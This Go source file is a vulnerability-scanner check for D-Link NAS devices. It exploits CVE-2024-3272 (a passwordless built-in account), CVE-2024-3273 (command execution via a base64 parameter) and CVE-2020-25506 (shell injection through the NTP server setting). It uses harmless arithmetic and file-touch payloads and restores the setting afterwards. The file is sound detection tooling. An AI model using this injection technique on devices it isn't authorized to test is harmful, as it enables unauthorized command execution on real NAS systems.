package apps

import (
	"bytes"
	"context"
	"encoding/base64"
	"fmt"
	"html"
	"net/http"
	"net/http/httptrace"
	"net/url"
	"regexp"
	"strconv"
	"strings"
	"sync/atomic"
	"time"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(DLinkNAS{}) }

const (
	ruleDLinkNASUser = "app.dlink.cve-2024-3272"
	ruleDLinkNASExec = "app.dlink.cve-2024-3273"
	ruleDLinkNASTime = "app.dlink.cve-2020-25506"
	dlinkNASPage     = "/cgi-bin/nas_sharing.cgi"
	dlinkNASSystem   = "/cgi-bin/system_mgr.cgi"
)

// The NAS's time settings, as cgi_get_time answers them.
var dlinkNASTime = regexp.MustCompile(`(?s)<time>.*<ntp_server>([^<]*)</ntp_server>`)

// DLinkNAS checks D-Link's NAS (DNS-320, DNS-320L, DNS-325, DNS-327L,
// DNS-340L and others) for nas_sharing.cgi's two flaws, and system_mgr.cgi's:
//
//   - CVE-2024-3272: it accepts the system's own messagebus account, which
//     has no password (auth_state 1; an account that doesn't exist gets 0).
//   - CVE-2024-3273: signed in so, cmd=15 runs what the system parameter
//     holds in base64, and answers its output. No shell reads it, and tabs
//     part its words: expr adds two random numbers.
//   - CVE-2020-25506: system_mgr.cgi answers without a session, and puts
//     the time server in a shell command: see dlinkNASClock.
//
// Validated in test/labs/firmware: the first two on the DNS-320L 1.11B01,
// the third on the DNS-320 2.00. The DNS-320 2.05B08 there has none of them:
// no such page, and a session needed.
type DLinkNAS struct{}

func (DLinkNAS) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.dlink-nas",
		Name: "D-Link NAS built-in account and command execution (CVE-2024-3272, CVE-2024-3273, CVE-2020-25506)",
		Description: "On D-Link's NAS, signs in to nas_sharing.cgi as messagebus with no password, compared with an " +
			"account that doesn't exist, and has it add two random numbers with expr. Asks system_mgr.cgi for the time settings without a session.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Escalates: []engine.Escalation{{Level: engine.Intrusive, Adds: "Has system_mgr.cgi's time server setting run a comparison " +
			"in the shell (CVE-2020-25506), and puts the setting back."}},
		Tags:  []string{"apps", "dlink", "nas", "device", "default-credentials", "cmdi", "rce"},
		Rules: []string{ruleDLinkNASUser, ruleDLinkNASExec, ruleDLinkNASTime},
	}
}

func (DLinkNAS) Run(ctx context.Context, env *engine.Env) error {
	nas := false
	for _, ex := range pages(env) {
		// The sign-in page's form, or its scripts.
		nas = nas || bytes.Contains(ex.Body, []byte("/cgi-bin/login_mgr.cgi")) || bytes.Contains(ex.Body, []byte("/web/function/rc4.js"))
	}
	if !nas {
		return nil
	}
	dlinkNASClock(ctx, env)
	ask := func(user, system string) *httpx.Exchange {
		q := url.Values{"user": {user}, "passwd": {""}, "cmd": {"15"}}
		if system != "" {
			q.Set("system", base64.StdEncoding.EncodeToString([]byte(system)))
		}
		ex, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: dlinkNASPage, RawQuery: q.Encode()}).String())
		if err != nil || ex.Response.StatusCode != http.StatusOK {
			return nil
		}
		return ex
	}
	const accepted = "<auth_state>1</auth_state>"
	ex := ask("messagebus", "")
	if ex == nil || !bytes.Contains(ex.Body, []byte(accepted)) {
		return nil
	}
	control := ask("yw"+strings.ToLower(inject.Letters(8)), "")
	if control == nil || !bytes.Contains(control.Body, []byte("<auth_state>0</auth_state>")) {
		return nil
	}
	at := env.Target.ResolveReference(&url.URL{Path: dlinkNASPage}).String()
	ev := ex.Evidence()
	ev.Highlight = accepted
	ev.Data = map[string]string{"username": "messagebus", "shown": "nas_sharing.cgi accepted messagebus with no password, and refused an account that doesn't exist"}
	env.Emit(finding.Finding{RuleID: ruleDLinkNASUser, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: at, Method: http.MethodGet, Parameter: "user", ParameterIn: "query"}, Evidence: ev})

	x, y := inject.Number(100000000, 499999999), inject.Number(100000000, 499999999)
	command, sum := "expr\t"+strconv.Itoa(x)+"\t+\t"+strconv.Itoa(y), strconv.Itoa(x+y)
	ex = ask("messagebus", command)
	if ex == nil || !bytes.Contains(ex.Body, []byte(sum)) {
		return nil
	}
	ev = ex.Evidence()
	ev.Payload, ev.Highlight = command, sum
	ev.Data = map[string]string{"shown": "nas_sharing.cgi ran expr with two random numbers, and answered their sum, " + sum}
	env.Emit(finding.Finding{RuleID: ruleDLinkNASExec, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: at, Method: http.MethodGet, Parameter: "system", ParameterIn: "query"}, Evidence: ev})
	return nil
}

// dlinkNASClock checks for CVE-2020-25506. Without a session, cgi_get_time
// shows that system_mgr.cgi needs none. cgi_ntp_time then puts its server
// in "(sntp -r %s >/dev/null) &", whose output goes nowhere, and waits up to
// ten seconds for sntp to leave /tmp/sntp_ok, which it deletes first. The
// probe's command makes that file when a sum is right, and the page answers
// early; it doesn't when the sum is wrong. The server is a setting, so that
// is intrusive, and the setting is put back.
func dlinkNASClock(ctx context.Context, env *engine.Env) {
	at := env.Target.ResolveReference(&url.URL{Path: dlinkNASSystem}).String()
	settings, err := env.HTTP.Get(ctx, at+"?cmd=cgi_get_time")
	if err != nil || settings.Response.StatusCode != http.StatusOK {
		return
	}
	m := dlinkNASTime.FindSubmatch(settings.Body)
	if m == nil {
		return
	}
	report := func(ex *httpx.Exchange, c finding.Confidence, loc finding.Location, payload, highlight, shown string) {
		ev := ex.Evidence()
		ev.Payload, ev.Highlight, ev.Data = payload, highlight, map[string]string{"shown": shown}
		loc.URL = at
		env.Emit(finding.Finding{RuleID: ruleDLinkNASTime, Confidence: c, Location: loc, Evidence: ev})
	}
	// set returns the time to the answer's first byte, 0 when none came: the
	// NAS doesn't always end the body (ex is nil then).
	set := func(ctx context.Context, server string) (first time.Duration, ex *httpx.Exchange) {
		ctx, cancel := context.WithTimeout(ctx, 14*time.Second)
		defer cancel()
		var sent, got atomic.Int64
		start := time.Now()
		ctx = httptrace.WithClientTrace(ctx, &httptrace.ClientTrace{
			WroteRequest:         func(httptrace.WroteRequestInfo) { sent.Store(int64(time.Since(start))) },
			GotFirstResponseByte: func() { got.Store(int64(time.Since(start))) },
		})
		form := url.Values{"cmd": {"cgi_ntp_time"}, "f_ntp_server": {server}}
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, at, strings.NewReader(form.Encode()))
		if err != nil {
			return 0, nil
		}
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		ex, err = env.HTTP.Do(req)
		if err != nil {
			ex = nil
		}
		return max(0, time.Duration(got.Load()-sent.Load())), ex
	}
	if env.Allows(engine.Intrusive) {
		payload, shown := "", settings
		var took []time.Duration
		for _, right := range []bool{true, false, true} {
			x, y := inject.Number(10000, 499999), inject.Number(10000, 499999)
			sum := x + y
			if !right {
				sum += inject.Number(1, 9)
			}
			// ${unset?word} ends the shell once word has run, before sntp.
			server := fmt.Sprintf("${yw?$([ $((%d+%d)) = %d ]&&echo>/tmp/sntp_ok)}", x, y, sum)
			first, ex := set(ctx, server)
			if first == 0 || (first < 5*time.Second) != right || (ex != nil && ex.Response.StatusCode != http.StatusOK) {
				break
			}
			took = append(took, first.Round(10*time.Millisecond))
			if right {
				payload = server
				if ex != nil {
					shown = ex
				}
			}
		}
		// Back to what it was, even when the scan is being stopped.
		rctx, cancel := context.WithTimeout(context.WithoutCancel(ctx), 30*time.Second)
		defer cancel()
		set(rctx, html.UnescapeString(string(m[1])))
		restored := "The setting was put back"
		if after, err := env.HTTP.Get(rctx, at+"?cmd=cgi_get_time"); err != nil || !bytes.Contains(after.Body, m[1]) || bytes.Contains(after.Body, []byte("sntp_ok")) {
			restored = fmt.Sprintf("The setting could not be put back: it was %q", m[1])
			env.Log.Warn("D-Link NAS: the time server setting could not be put back", "was", string(m[1]))
		}
		if len(took) == 3 {
			report(shown, finding.ConfidenceCertain, finding.Location{Method: http.MethodPost, Parameter: "f_ntp_server", ParameterIn: "body"}, payload, "",
				fmt.Sprintf("without a session, the time server's command made the file the page waits for when its sum was right, and not when it was wrong: "+
					"answers after %v (right, wrong, right). %s", took, restored))
			return
		}
	}
	report(settings, finding.ConfidenceTentative, finding.Location{Method: http.MethodGet}, "", "<ntp_server>",
		"system_mgr.cgi answered the time settings without a session; in the firmware where it does, the time server it takes is run in a shell. "+
			"--level intrusive tests that")
}
